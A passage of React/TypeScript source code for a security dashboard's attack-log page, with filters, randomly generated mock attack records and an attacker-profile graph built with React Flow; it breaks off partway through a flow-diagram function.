// 1. 引入
import React, { useState, useEffect, useMemo, useCallback, useRef } from 'react';
import { Card, Table, Button, Space, Form, Row, Col, Modal, message, Typography, Tag, Drawer, Input, InputNumber, Radio, Empty, Tabs, Descriptions } from 'antd';
import { StarOutlined, StarFilled, SearchOutlined, ReloadOutlined, SaveOutlined, ExportOutlined, DeleteOutlined, PlusOutlined, MinusOutlined } from '@ant-design/icons';
import dayjs from 'dayjs';
import AttackTrendCard from '@/components/AttackTrendCard';
import LabelSelect from '@/components/LabelSelect';
import LabelInput from '@/components/LabelInput';
import LabelCascader from '@/components/LabelCascader';
import { US, CN, GB, FR, DE } from 'country-flag-icons/react/3x2';
import AttackPathVisualization from '@/components/AttackPathVisualization';
import { useAuthSimulation } from '@/contexts/AuthSimulationContext';
import { ReactFlow, Background, Controls, Handle, Position, MarkerType, Node, Edge } from '@xyflow/react';
import '@xyflow/react/dist/style.css';

// 攻击者画像样式
const attackPortraitStyles = `
  .attack-portrait-flow .react-flow__attribution {
    display: none !important;
  }

  .attack-portrait-node:hover .react-flow__handle {
    opacity: 1 !important;
  }

  .attack-portrait-flow .react-flow__edge-path {
    stroke-width: 1;
  }

  .attack-portrait-flow .react-flow__arrowhead {
    fill: #b1b1b7;
    stroke: #b1b1b7;
  }
`;

// 攻击者画像节点组件
const AttackPortraitNode: React.FC<{ data: any }> = ({ data }) => {
    const isLargeNode = data.isLarge;
    const isChild = data.isChild;
    const isSubChild = data.isSubChild;
    const isActivityNode = data.isActivityNode;

    let nodeWidth = '200px';
    if (isActivityNode) {
        nodeWidth = '960px';
    } else if (isLargeNode) {
        nodeWidth = '600px';
    } else if (isSubChild) {
        nodeWidth = '300px';
    } else if (isChild) {
        nodeWidth = '140px';
    }

    return (
        <div
            className="attack-portrait-node"
            style={{
                padding: isActivityNode ? '20px 0' : (isChild ? '10px 15px' : '20px'),
                border: '1px solid #d9d9d9',
                borderRadius: '4px',
                backgroundColor: '#fff',
                width: nodeWidth,
                minWidth: nodeWidth,
                textAlign: 'center',
                boxSizing: 'border-box',
            }}
        >
            <Handle
                type="target"
                position={Position.Top}
                style={{
                    background: '#555',
                    width: 8,
                    height: 8,
                    opacity: 0,
                    transition: 'opacity 0.2s',
                    left: '50%',
                    transform: 'translateX(-50%)'
                }}
            />
            <Handle
                type="source"
                position={Position.Bottom}
                style={{
                    background: '#555',
                    width: 8,
                    height: 8,
                    opacity: 0,
                    transition: 'opacity 0.2s',
                    left: '50%',
                    transform: 'translateX(-50%)'
                }}
            />
            {data.label as React.ReactNode}
        </div>
    );
};

// 自定义可展开节点组件
const ExpandableNode = ({ data }: { data: any }) => {
    const isExpanded = data.isExpanded;
    const hasChildren = data.children && data.children.length > 0;

    return (
        <div
            style={{
                padding: '12px 16px',
                borderRadius: '6px',
                border: '1px solid #d9d9d9',
                background: data.bgColor || '#fff',
                color: '#000',
                minWidth: '120px',
                position: 'relative',
            }}
        >
            <Handle
                type="target"
                position={Position.Left}
                style={{ opacity: 0, pointerEvents: 'none' }}
            />
            <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between', gap: '8px' }}>
                <Typography.Text
                    strong={data.level === 0}
                    style={{ color: '#000', fontSize: data.level === 0 ? '14px' : '13px' }}
                >
                    {data.label}
                </Typography.Text>
                {hasChildren && (
                    <Button
                        type="text"
                        size="small"
                        icon={isExpanded ? <MinusOutlined /> : <PlusOutlined />}
                        onClick={data.onToggle}
                        style={{
                            padding: '0 4px',
                            height: '20px',
                            minWidth: '20px',
                            color: '#bfbfbf',
                        }}
                    />
                )}
            </div>
            <Handle
                type="source"
                position={Position.Right}
                style={{ opacity: 0, pointerEvents: 'none' }}
            />
        </div>
    );
};

const nodeTypes = {
    expandable: ExpandableNode,
    attackPortraitNode: AttackPortraitNode,
};

// 2. 类型定义
// 定义筛选条件的类型
interface FilterValues {
    intelType?: string;  // 威胁类型
    threatLevel?: string; // 威胁等级
    intelSource?: string; // 命中情报源
    action?: string;      // 处理动作
    attackIp?: string;    // 攻击IP
    targetIp?: string;    // 被攻击IP
    location?: string[];   // 归属地
    attackCountMin?: number; // 攻击次数最小值
    attackCountMax?: number; // 攻击次数最大值
}

// 定义保存的筛选条件的类型
interface SavedFilter {
    id: string;           // 筛选条件的唯一标识符
    name: string;         // 筛选条件的名称
    conditions: FilterValues; // 筛选条件的具体内容
    createTime: string;   // 创建时间
}

// 定义聚合攻击日志数据的接口
interface AttackLog {
    key: string;
    lastAttackTime: string;  // 最近攻击时间
    attackIp: string;        // 攻击IP
    location: string;        // 归属地
    targetIp: string;        // 被攻击IP
    intelType: string;       // 威胁类型
    threatLevel: string;     // 威胁等级
    action: string;          // 处理动作
    alertLevel: '线索' | '事件';  // 告警分级
    intelSource: string;     // 命中情报源
    attackCount: number;     // 攻击次数
    attackStatus?: '攻击成功' | '攻击失败';
    tags?: string[];
    // 详情需要的额外字段
    targetPort?: string;
    lastAttackUnit?: string;
    requestInfo?: {
        protocol: string;
        url: string;
        dnsName: string;
        method: string;
        headers: {
            'User-Agent': string;
            'Accept': string;
            'Content-Type': string;
            'X-Forwarded-For': string;
            'Host': string;
            'Connection': string;
            'Accept-Encoding': string;
            'Accept-Language': string;
        };
        body: {
            payload: string;
            size: string;
            type: string;
            timestamp: string;
        };
    };
    responseInfo?: {
        headers: {
            'Content-Type': string;
            'Server': string;
            'Date': string;
            'Content-Length': string;
        };
        statusCode: number;
        body: {
            status: number;
            message: string;
            data: string;
        };
    };
    localVerification?: {
        ruleName: string;
        protocolNumber: string;
        protocolType: string;
        attackType: string;
        malformedPacketLength: number;
        attackFeatures: string;
        aiDetection: 'hit' | 'miss';
    };
}

// 定义时间单位类型
interface TimeUnit {
    label: string;
    value: string;
    multiplier: number;
}

// 4. Mock数据和常量
const MOCK_DATA_CONFIG = {
    locations: [
        '中国 | 北京',
        '中国 | 上海',
        '中国 | 广州',
        '中国 | 深圳',
        '中国 | 杭州',
        '美国 | 纽约',
        '美国 | 洛杉矶',
        '英国 | 伦敦',
        '法国 | 巴黎',
        '德国 | 柏林'
    ],
    intelTypes: [
        '网络爬虫',
        '命令注入',
        '代码注入',
        'SQL注入',
        'LDAP注入',
        'XPATH注入',
        'XML注入',
        'SSI注入',
        '跨站脚本攻击',
        '组件漏洞攻击',
        '未授权访问',
        '认证和授权漏洞',
        '反序列化漏洞',
        'webshell',
        '文件包含',
        '主机扫描攻击',
        '主机权限提升',
        '操作系统漏洞',
        '应用程序漏洞',
        'WEB应用漏洞',
        '数据库漏洞',
        '网络设备漏洞',
        '安全产品漏洞',
        '智能设备漏洞',
        '区块链漏洞',
        '工业控制系统漏洞',
        '应用程序暴力破解攻击',
        '操作系统暴力破解攻击',
        '网络设备暴力破解攻击',
        '数据库暴力破解',
        '隐蔽隧道',
        '后门攻击',
        '木马蠕虫攻击',
        'DNS恶意请求攻击',
        '敏感信息泄露',
        '黑客工具特征',
        '主机失陷',
        '异常连接',
        '未公开漏洞攻击',
        'HTTP请求走私',
        '挖矿行为',
        '会话劫持',
        '应用层拒绝服务攻击',
        '网络层拒绝服务攻击',
        '临时Email邮箱通信'
    ],
    threatLevels: ['高危', '中危', '低危'],
    actions: ['阻断', '监控'],
    intelSources: ['公有情报源', '私有情报源'],
};

// 生成聚合后的攻击日志数据
const generateMockData = (): AttackLog[] => {
    // 从给定数组中随机选择一个元素
    const getRandomItem = (arr: any[]) => arr[Math.floor(Math.random() * arr.length)];
    // 生成一个在指定范围内的随机整数
    const getRandomNumber = (min: number, max: number) => Math.floor(Math.random() * (max - min + 1)) + min;
    // 生成一个随机的IP地址，格式为 "x.x.x.x"
    const getRandomIp = () => Array.from({ length: 4 }, () => getRandomNumber(0, 255)).join('.');

    // 添加名称脱敏处理函数
    const maskOrganizationName = (name: string) => {
        if (name.length <= 2) return name;
        return name.charAt(0) + '*'.repeat(name.length - 2) + name.charAt(name.length - 1);
    };

    const organizations = [
        '中国移动集团',
        '华为技术有限公司',
        '清华大学',
        '北京协和医院',
        '中国石油集团',
        '阿里巴巴集团',
        '浙江大学',
        '四川省人民医院',
        '中国建设银行',
        '腾讯科技集团',
        '复旦大学',
        '北京大学人民医院',
        '中国电信集团',
        '中国联通集团',
        '上海交通大学'
    ];

    // 生成聚合后的攻击记录
    return Array.from({ length: 50 }, (_, index) => ({
        key: String(index + 1),
        lastAttackTime: dayjs().subtract(getRandomNumber(0, 72), 'hour').format('YYYY-MM-DD HH:mm:ss'),
        attackIp: getRandomIp(),
        location: getRandomItem(MOCK_DATA_CONFIG.locations),
        targetIp: `192.168.${getRandomNumber(0, 255)}.${getRandomNumber(0, 255)}`,
        intelType: getRandomItem(MOCK_DATA_CONFIG.intelTypes),
        threatLevel: getRandomItem(MOCK_DATA_CONFIG.threatLevels),
        action: getRandomItem(MOCK_DATA_CONFIG.actions),
        alertLevel: getRandomItem(['线索', '事件']) as '线索' | '事件',
        intelSource: getRandomItem(MOCK_DATA_CONFIG.intelSources),
        attackCount: getRandomNumber(1, 500),  // 攻击次数
        attackStatus: getRandomItem(['攻击成功', '攻击失败']) as '攻击成功' | '攻击失败',
        tags: Array.from({ length: Math.floor(Math.random() * 10) + 5 }, () => getRandomItem(['挖矿', 'C2', '僵尸网络', '高危', '境外IP', '恶意软件', 'APT', '爬虫', '扫描器', '暴力破解', '漏洞利用', '后门', '特洛伊木马', '勒索软件', '间谍软件', 'DDoS', '网络钓鱼', '社交工程'])),
        // 详情需要的额外字段
        targetPort: String(getRandomNumber(0, 65535)),
        lastAttackUnit: maskOrganizationName(getRandomItem(organizations)),
        requestInfo: {
            protocol: ['http', 'https', 'dns', 'tcp', 'udp'][Math.floor(Math.random() * 5)],
            url: `example.com/api/endpoint/${Math.floor(Math.random() * 1000)}`,
            dnsName: `subdomain${Math.floor(Math.random() * 100)}.example.com`,
            method: ['GET', 'POST', 'PUT', 'DELETE'][Math.floor(Math.random() * 4)],
            headers: {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                'Accept': 'application/json',
                'Content-Type': 'application/json',
                'X-Forwarded-For': getRandomIp(),
                'Host': 'example.com',
                'Connection': 'keep-alive',
                'Accept-Encoding': 'gzip, deflate, br',
                'Accept-Language': 'zh-CN,zh;q=0.9,en;q=0.8',
            },
            body: {
                payload: 'Base64编码的请求内容...',
                size: Math.floor(Math.random() * 1000) + 'bytes',
                type: ['SQL注入', 'XSS攻击', '命令注入', 'WebShell'][Math.floor(Math.random() * 4)],
                timestamp: new Date().toISOString()
            }
        },
        responseInfo: {
            headers: {
                'Content-Type': 'application/json',
                'Server': 'nginx/1.18.0',
                'Date': new Date().toUTCString(),
                'Content-Length': String(Math.floor(Math.random() * 1000))
            },
            statusCode: [200, 400, 403, 404, 500][Math.floor(Math.random() * 5)],
            body: {
                status: [200, 400, 403, 404, 500][Math.floor(Math.random() * 5)],
                message: ['Success', 'Bad Request', 'Forbidden', 'Not Found', 'Server Error'][Math.floor(Math.random() * 5)],
                data: 'Base64编码的响应内容...'
            }
        },
        localVerification: {
            ruleName: ['SQL注入检测', 'XSS攻击检测', '命令注入检测', 'WebShell检测'][Math.floor(Math.random() * 4)],
            protocolNumber: '323-2',
            protocolType: 'HTTPS',
            attackType: ['SQL注入', 'XSS攻击', '命令注入', 'WebShell'][Math.floor(Math.random() * 4)],
            malformedPacketLength: Math.floor(Math.random() * 1000),
            attackFeatures: ['特征1：异常字符串', '特征2：恶意代码片段', '特征3：非法请求参数'][Math.floor(Math.random() * 3)],
            aiDetection: Math.random() < 0.5 ? 'hit' : 'miss' as 'hit' | 'miss'
        }
    }));
};

const FILTER_OPTIONS = {
    intelType: MOCK_DATA_CONFIG.intelTypes,
    threatLevel: MOCK_DATA_CONFIG.threatLevels,
    action: MOCK_DATA_CONFIG.actions,
    intelSource: MOCK_DATA_CONFIG.intelSources,
};

// 添加获取国旗组件的辅助函数
const getFlagComponent = (country: string) => {
    const componentMap: { [key: string]: any } = {
        '美国': US,
        '中国': CN,
        '英国': GB,
        '法国': FR,
        '德国': DE,
    };
    return componentMap[country];
};

// 在文件顶部其他辅助函数旁边添加
const getProtocolColor = (protocol: string) => {
    const p = protocol?.toLowerCase();
    if (['http', 'https'].includes(p)) return 'blue';
    if (['dns', 'ftp', 'smtp'].includes(p)) return 'geekblue';
    return 'cyan';
};

// 5. 组件定义
const AttackLogs: React.FC = () => {
    const { selectedPermissions } = useAuthSimulation();
    // 状态定义
    const [selectedRows, setSelectedRows] = useState<any[]>([]);
    const [filterValues, setFilterValues] = useState<FilterValues>({});
    const [form] = Form.useForm();
    const [savedFilters, setSavedFilters] = useState<SavedFilter[]>([]);
    const [filterName, setFilterName] = useState('');
    const [modalState, setModalState] = useState({
        isFilterModalVisible: false,
        isDetailVisible: false,
        isIpDrawerVisible: false,
        isChartsExpanded: false,
    });
    const [selectedLog, setSelectedLog] = useState<any>(null);
    const [favoriteIps, setFavoriteIps] = useState<string[]>([]);
    const [mockData, setMockData] = useState<AttackLog[]>([]);
    const [timeModalVisible, setTimeModalVisible] = useState(false);
    const [listType, setListType] = useState<'black' | 'white'>('black');
    const [duration, setDuration] = useState<number>(0);
    const [timeUnit, setTimeUnit] = useState<string>('hour');
    const prevDurationRef = useRef<number>(0);

    // 攻击者画像状态
    const [portraitExpandedNodes, setPortraitExpandedNodes] = useState<Set<string>>(new Set());
    const [portraitExpandedSubNodes, setPortraitExpandedSubNodes] = useState<Set<string>>(new Set());

    // 攻击者画像mock数据
    const attackPortraitMockData = useMemo(() => ({
        target: [
            { id: 'target-2', name: '北***局', count: 23 },
            { id: 'target-1', name: '中***院', count: 15 },
            { id: 'target-3', name: '航***院', count: 8 }
        ],
        method: [
            {
                id: 'method-1',
                name: 'SQL注入',
                count: 45,
                children: [
                    { id: 'method-1-1', name: 'Wordpress 2.2 SQL注入攻击尝试- xmlrpc.php 联合查询', count: 12 },
                    { id: 'method-1-2', name: 'MySQL盲注攻击', count: 8 },
                    { id: 'method-1-3', name: 'Oracle注入尝试', count: 4 }
                ]
            },
            { id: 'method-2', name: 'XSS攻击', count: 32 },
            { id: 'method-3', name: '暴力破解', count: 28 }
        ],
        industry: [
            { id: 'industry-1', name: '互联网', count: 56 },
            { id: 'industry-2', name: '制造业', count: 34 },
            { id: 'industry-3', name: '医疗卫生', count: 21 }
        ],
        port: [
            { id: 'port-1', name: '80', count: 78 },
            { id: 'port-2', name: '443', count: 65 },
            { id: 'port-3', name: '22', count: 43 }
        ]
    }), []);

    // 处理攻击画像节点点击
    const handlePortraitNodeClick = (nodeId: string) => {
        setPortraitExpandedNodes((prev) => {
            const newSet = new Set(prev);
            if (newSet.has(nodeId)) {
                newSet.delete(nodeId);
            } else {
                newSet.add(nodeId);
            }
            return newSet;
        });
    };

    // 处理攻击画像子节点点击
    const handlePortraitSubNodeClick = (nodeId: string) => {
        setPortraitExpandedSubNodes((prev) => {
            const newSet = new Set(prev);
            if (newSet.has(nodeId)) {
                newSet.delete(nodeId);
            } else {
                newSet.add(nodeId);
            }
            return newSet;
        });
    };

    // 动态生成攻击画像的nodes和edges
    const getAttackPortraitData = useCallback(() => {
        const nodes: any[] = [];
        const edges: any[] = [];

        const MAIN_NODE_WIDTH = 200;
        const CHILD_NODE_WIDTH = 140;
        const SUBCHILD_NODE_WIDTH = 300;
        const CHILD_NODE_SPACING = 20;
        const SUBCHILD_NODE_SPACING = 20;
        const GROUP_SPACING = 40;
        const IP_Y = 50;
        const ACTIVITY_Y = 250;
        const MAIN_Y = 520;
        const CHILD_Y = 670;
        const SUBCHILD_Y = 820;
        const EDGE_COLOR = '#b1b1b7';

        // 获取当前选中记录的攻击IP
        const currentAttackIp = selectedLog?.attackIp || '未知IP';

        // 四个主节点配置
        const mainNodesConfig = [
            {
                id: 'target',
                icon: '/images/mubiao.png',
                bgColor: '#E0F4FB',
                borderColor: '#0D75D6',
                color: '#333333',
                label: '攻击目标TOP10',
                data: attackPortraitMockData.target
            },
            {
                id: 'method',
                icon: '/images/shoufa.png',
                bgColor: '#DFF6E6',
                borderColor: '#2DA172',
                color: '#333333',
                label: '攻击手法TOP10',
                data: attackPortraitMockData.method
            },
            {
                id: 'industry',
                icon: '/images/hangye.png',
                bgColor: '#FBF0DE',
                borderColor: '#F08422',
                color: '#333333',
                label: '攻击行业TOP10',
                data: attackPortraitMockData.industry
            },
            {
                id: 'port',
                icon: '/images/duankou.png',
                bgColor: '#FCDEDC',
                borderColor: '#C54041',
                color: '#333333',
                label: '攻击端口TOP10',
                data: attackPortraitMockData.port
            }
        ];

        // 计算每个组的宽度和位置
        const groupInfos = mainNodesConfig.map(config => {
            const isExpanded = portraitExpandedNodes.has(config.id);
            const childCount = config.data.length;

            let groupWidth;
            if (isExpanded && childCount > 0) {
                groupWidth = childCount * CHILD_NODE_WIDTH + (childCount - 1) * CHILD_NODE_SPACING;
            } else {
                groupWidth = MAIN_NODE_WIDTH;
            }

            return {
                config,
                groupWidth,
                isExpanded,
                childCount
            };
        });

        // 计算所有组的总宽度
        const totalWidth = groupInfos.reduce((sum, info, index) => {
            return sum + info.groupWidth + (index < groupInfos.length - 1 ? GROUP_SPACING : 0);
        }, 0);

        // 计算起始 X 位置（整体居中）
        const startX = -totalWidth / 2;

        // IP节点（居中）
        nodes.push({
            id: 'ip',
            type: 'attackPortraitNode',
            position: { x: -300, y: IP_Y },
            data: {
                isLarge: true,
                label: (
                    <div>
                        <div style={{ fontSize: '24px', fontWeight: 'bold', marginBottom: '10px', textAlign: 'left', display: 'flex', alignItems: 'center', gap: '8px' }}>
                            <img src="/images/huaxiang.png" alt="" style={{ width: '24px', height: '24px' }} />
                            <span>{currentAttackIp}</span>
                        </div>
                        <div style={{ display: 'flex', gap: '20px', color: '#999' }}>
                            <div style={{ flex: 1 }}>
                                <div style={{ fontSize: '12px', marginBottom: '4px', textAlign: 'left' }}>首次攻击时间：2025-01-23</div>
                                <div style={{ fontSize: '12px', marginBottom: '4px', textAlign: 'left' }}>最近攻击时间：2026-01-03</div>
                                <div style={{ fontSize: '12px', textAlign: 'left' }}>关联APT组织：海莲花</div>
                            </div>
                            <div style={{ flex: 1 }}>
                                <div style={{ fontSize: '12px', marginBottom: '4px', textAlign: 'left' }}>资产类型：云计算基础设施</div>
                                <div style={{ fontSize: '12px', marginBottom: '4px', textAlign: 'left' }}>地理位置：中国 福建 福州</div>
                                <div style={{ fontSize: '12px', textAlign: 'left' }}>运营商：阿里云</div>
                            </div>
                        </div>
                    </div>
                )
            }
        });

        // 活跃状态节点（折线图）
        const activityData = [
            { month: '2024-01', value: 120 },
            { month: '2024-02', value: 200 },
            { month: '2024-03', value: 150 },
            { month: '2024-04', value: 280 },
            { month: '2024-05', value: 210 },
            { month: '2024-06', value: 340 },
            { month: '2024-07', value: 260 },
            { month: '2024-08', value: 380 },
            { month: '2024-09', value: 290 },
            { month: '2024-10', value: 420 },
            { month: '2024-11', value: 350 },
            { month: '2024-12', value: 460 },
            { month: '2025-01', value: 380 },
            { month: '2025-02', value: 520 },
            { month: '2025-03', value: 430 },
            { month: '2025-04', value: 560 },
            { month: '2025-05', value: 490 },
            { month: '2025-06', value: 610 },
            { month: '2025-07', value: 540 },
            { month: '2025-08', value: 680 },
            { month: '2025-09', value: 590 },
            { month: '2025-10', value: 720 },
            { month: '2025-11', value: 650 },
            { month: '2025-12', value: 780 }
        ];
        const maxValue = Math.max(...activityData.map(d => d.value));
        const chartWidth = 900;
        const chartHeight = 80;
        const padding = 10;

        nodes.push({
            id: 'activity',
            type: 'attackPortraitNode',
            position: { x: -480, y: ACTIVITY_Y },
            data: {
                isLarge: true,
                isActivityNode: true,
                label: (
                    <div style={{ width: '100%', padding: '0 20px' }}>
                        <div style={{ fontSize: '14px', fontWeight: 600, marginBottom: '12px', textAlign: 'center', color: '#333' }}>
                            活跃状态：持续活跃期
                        </div>
                        <svg width={chartWidth} height={chartHeight} style={{ overflow: 'visible' }}>
                            <defs>
                                <linearGradient id="areaGradient" x1="0" y1="0" x2="0" y2="1">
                                    <stop offset="0%" stopColor="#1890ff" stopOpacity="0.4" />
                                    <stop offset="100%" stopColor="#1890ff" stopOpacity="0.05" />
                                </linearGradient>
                            </defs>

                            <line x1={padding} y1={0} x2={padding} y2={chartHeight - 20} stroke="#e0e0e0" strokeWidth="1" />
                            <line x1={padding} y1={chartHeight - 20} x2={chartWidth - padding} y2={chartHeight - 20} stroke="#e0e0e0" strokeWidth="1" />

                            <path
                                d={`
                                    M ${padding},${chartHeight - 20}
                                    ${activityData.map((d, i) => {
                                    const x = padding + (i / (activityData.length - 1)) * (chartWidth - 2 * padding);
                                    const y = chartHeight - 20 - ((d.value / maxValue) * (chartHeight - 30));
                                    return `L ${x},${y}`;
                                }).join(' ')}
                                    L ${chartWidth - padding},${chartHeight - 20}
                                    Z
                                `}
                                fill="url(#areaGradient)"
                            />

                            <polyline
                                points={activityData.map((d, i) => {
                                    const x = padding + (i / (activityData.length - 1)) * (chartWidth - 2 * padding);
                                    const y = chartHeight - 20 - ((d.value / maxValue) * (chartHeight - 30));
                                    return `${x},${y}`;
                                }).join(' ')}
                                fill="none"
                                stroke="#1890ff"
                                strokeWidth="2"
                            />

                            {activityData.map((d, i) => {
                                const x = padding + (i / (activityData.length - 1)) * (chartWidth - 2 * padding);
                                const y = chartHeight - 20 - ((d.value / maxValue) * (chartHeight - 30));
                                const showLabel = i % 3 === 0 || i === activityData.length - 1;
                                return (
                                    <g key={i}>
                                        <circle cx={x} cy={y} r="2.5" fill="#1890ff" stroke="#fff" strokeWidth="1.5" />
                                        {showLabel && (
                                            <text x={x} y={chartHeight - 5} fontSize="9" textAnchor="middle" fill="#999">
                                                {d.month}
                                            </text>
                                        )}
                                    </g>
                                );
                            })}
                        </svg>
                    </div>
                )
            }
        });

        // IP到活跃状态节点的连接线
        edges.push({
            id: 'e-ip-activity',
            source: 'ip',
            target: 'activity',
            type: 'smoothstep',
            animated: true,
            style: { stroke: EDGE_COLOR, strokeWidth: 1, strokeDasharray: '5,5' },
            markerEnd: { type: MarkerType.ArrowClosed, color: EDGE_COLOR }
        });

        // 添加主节点和子节点
        let currentX = startX;
        groupInfos.forEach(({ config, groupWidth, isExpanded, childCount }) => {
            const mainNodeX = currentX + groupWidth / 2 - MAIN_NODE_WIDTH / 2;

            nodes.push({
                id: config.id,
                type: 'attackPortraitNode',
                position: { x: mainNodeX, y: MAIN_Y },
                data: {
                    isLarge: false,
                    label: (
                        <div style={{ fontSize: '14px', display: 'flex', alignItems: 'center', gap: '8px', justifyContent: 'center', cursor: 'pointer', whiteSpace: 'nowrap' }}>
                            <div style={{
                                width: '32px',
                                height: '32px',
                                borderRadius: '50%',
                                backgroundColor: config.bgColor,
                                display: 'flex',
                                alignItems: 'center',
                                justifyContent: 'center',
                                flexShrink: 0
                            }}>
                                <img src={config.icon} alt="" style={{ width: '18px', height: '18px' }} />
                            </div>
                            <span style={{ color: config.color, fontWeight: 600 }}>{config.label}</span>
                            <span style={{ fontSize: '12px', color: '#999' }}>
                                {isExpanded ? '▲' : '▼'}
                            </span>
                        </div>
                    )
                }
            });

            edges.push({
                id: `e-activity-${config.id}`,
                source: 'activity',
                target: config.id,
                type: 'smoothstep',
                animated: true,
                style: { stroke: EDGE_COLOR, strokeWidth: 1, strokeDasharray: '5,5' },
                markerEnd: { type: MarkerType.ArrowClosed, color: EDGE_COLOR }
            });

            if (isExpanded && childCount > 0) {
                const childrenTotalWidth = childCount * CHILD_NODE_WIDTH + (childCount - 1) * CHILD_NODE_SPACING;
                const mainNodeCenterX = mainNodeX + MAIN_NODE_WIDTH / 2;
                const childrenStartX = mainNodeCenterX - childrenTotalWidth / 2;

                config.data.forEach((item: any, index: number) => {
                    const childId = item.id;
                    const childX = childrenStartX + index * (CHILD_NODE_WIDTH + CHILD_NODE_SPACING);
                    const hasChildren = item.children && item.children.length > 0;
                    const isSubExpanded = portraitExpandedSubNodes.has(childId);

                    nodes.push({
                        id: childId,
                        type: 'attackPortraitNode',
                        position: { x: childX, y: CHILD_Y },
                        data: {
                            isLarge: false,
                            isChild: true,
                            label: (
                                <div style={{
                                    fontSize: '12px',
                                    textAlign: 'center',
                                    cursor: hasChildren ? 'pointer' : 'default',
                                    width: '100%',
                                    display: 'flex',
                                    flexDirection: 'column',
                                    alignItems: 'center',
                                    gap: '2px'
                                }}>
                                    <div style={{
                                        display: 'flex',
                                        alignItems: 'center',
                                        justifyContent: 'center',
                                        gap: '4px',
                                        whiteSpace: 'nowrap'
                                    }}>
                                        <span style={{ fontWeight: 600 }}>{item.name}</span>
                                        {hasChildren && (
                                            <span style={{ fontSize: '10px', color: '#999' }}>
                                                {isSubExpanded ? '▲' : '▼'}
                                            </span>
                                        )}
                                    </div>
                                    <div style={{ color: '#999', whiteSpace: 'nowrap', fontSize: '12px' }}>
                                        ({item.count}次)
                                    </div>
                                </div>
                            )
                        }
                    });

                    edges.push({
                        id: `e-${config.id}-${childId}`,
                        source: config.id,
                        target: childId,
                        type: 'smoothstep',
                        animated: true,
                        style: { stroke: EDGE_COLOR, strokeWidth: 1, strokeDasharray: '5,5' },
                        markerEnd: { type: MarkerType.ArrowClosed, color: EDGE_COLOR }
                    });

                    if (hasChildren && isSubExpanded) {
                        const subChildren = item.children;
                        const subChildCount = subChildren.length;
                        const subChildrenTotalWidth = subChildCount * SUBCHILD_NODE_WIDTH + (subChildCount - 1) * SUBCHILD_NODE_SPACING;
                        const childCenterX = childX + CHILD_NODE_WIDTH / 2;
                        const subChildrenStartX = childCenterX - subChildrenTotalWidth / 2;

                        subChildren.forEach((subItem: any, subIndex: number) => {
                            const subChildId = subItem.id;
                            const subChildX = subChildrenStartX + subIndex * (SUBCHILD_NODE_WIDTH + SUBCHILD_NODE_SPACING);

                            nodes.push({
                                id: subChildId,
                                type: 'attackPortraitNode',
                                position: { x: subChildX, y: SUBCHILD_Y },
                                data: {
                                    isLarge: false,
                                    isChild: false,
                                    isSubChild: true,
                                    label: (
                                        <div style={{
                                            fontSize: '11px',
                                            textAlign: 'center',
                                            padding: '0 4px',
                                            lineHeight: '1.6',
                                            width: '100%',
                                            overflow: 'hidden'
                                        }}>
                                            <div style={{
                                                fontWeight: 600,
                                                marginBottom: '4px',
                                                whiteSpace: 'nowrap',
                                                overflow: 'hidden',
                                                textOverflow: 'ellipsis',
                                                width: '100%'
                                            }} title={subItem.name}>
                                                {subItem.name}
                                            </div>
                                            <div style={{ color: '#999', whiteSpace: 'nowrap' }}>({subItem.count}次)</div>
                                        </div>
                                    )
                                }
                            });

                            edges.push({
                                id: `e-${childId}-${subChildId}`,
                                source: childId,
                                target: subChildId,
                                type: 'smoothstep',
                                animated: true,
                                style: { stroke: EDGE_COLOR, strokeWidth: 1, strokeDasharray: '5,5' },
                                markerEnd: { type: MarkerType.ArrowClosed, color: EDGE_COLOR }
                            });
                        });
                    }
                });
            }

            currentX += groupWidth + GROUP_SPACING;
        });

        return { attackNodes: nodes, attackEdges: edges };
    }, [portraitExpandedNodes, portraitExpandedSubNodes, attackPortraitMockData, selectedLog]);

    const [expandedNodes, setExpandedNodes] = useState<Set<string>>(new Set(['clues-parent', 'events-parent']));

    // 切换节点展开/折叠状态
    const toggleNode = useCallback((nodeId: string) => {
        setExpandedNodes(prev => {
            const newSet = new Set(prev);
            if (newSet.has(nodeId)) {
                newSet.delete(nodeId);
            } else {
                newSet.add(nodeId);
            }
            return newSet;
        });
    }, []);

    // 生成 ReactFlow 节点和边
    const getFlowData = useCallback((customIp?: string) => {
        const nodes: Node[] = [];
        const edges: Edge[] = [];

        // 第二层：攻击线索和攻击事件
        const cluesData = [
            { name: '命令注入', count: 1 },
            { name: 'SQL注入', count: 1 },
            { name: '反序列化漏洞', count: 1 },
        ];

        const eventsData = [
            { name: 'WebShell攻击', count: 8 },
            { name: '主机失陷', count: 5 },
        ];

        const nodeSpacing = 70;

        // 计算攻击线索子节点的Y坐标和中点
        const cluesStartY = 20;
        const cluesChildrenYs = cluesData.map((_, index) => cluesStartY + index * nodeSpacing);
        const cluesParentY = (cluesChildrenYs[0] + cluesChildrenYs[cluesChildrenYs.length - 1]) / 2;

        // 计算攻击事件子节点的Y坐标和中点
        const eventsStartY = 260;
        const eventsChildrenYs = eventsData.map((_, index) => eventsStartY + index * nodeSpacing);
        const eventsParentY = (eventsChildrenYs[0] + eventsChildrenYs[eventsChildrenYs.length - 1]) / 2;

        // 计算攻击IP的Y坐标（攻击线索和攻击事件的中点）
        const attackIpY = (cluesParentY + eventsParentY) / 2;

        // 第一层：攻击IP节点
        const attackIp = customIp || selectedLog?.attackIp || '未知IP';
        nodes.push({
            id: 'attack-ip',
            type: 'expandable',
            position: { x: 50, y: attackIpY },
            data: {
                label: attackIp,
                level: 0,
                isExpanded: false,
                children: [],
            },
        });

        // 攻击线索节点（父节点居中于子节点）
        nodes.push({
            id: 'clues-parent',
            type: 'expandable',
            position: { x: 300, y: cluesParentY },
            data: {
                label: `攻击线索 (${cluesData.length})`,
                level: 1,
                isExpanded: expandedNodes.has('clues-parent'),
                children: cluesData,
                onToggle: () => toggleNode('clues-parent'),
            },
        });

        edges.push({
            id: 'e-attack-clues',
            source: 'attack-ip',
            target: 'clues-parent',
            animated: true,
        });

        // 如果攻击线索展开，显示子节点
        if (expandedNodes.has('clues-parent')) {
            cluesData.forEach((clue, index) => {
                const nodeId = `clue-${index}`;
                // 特殊处理"命令注入" (index === 0)
                const hasChildren = index === 0;

                nodes.push({
                    id: nodeId,
                    type: 'expandable',
                    position: { x: 600, y: cluesChildrenYs[index] },
                    data: {
                        label: `${clue.name} (${clue.count})`,
                        level: 2,
                        isExpanded: expandedNodes.has(nodeId),
                        children: hasChildren ? [{ id: 'child' }] : [],
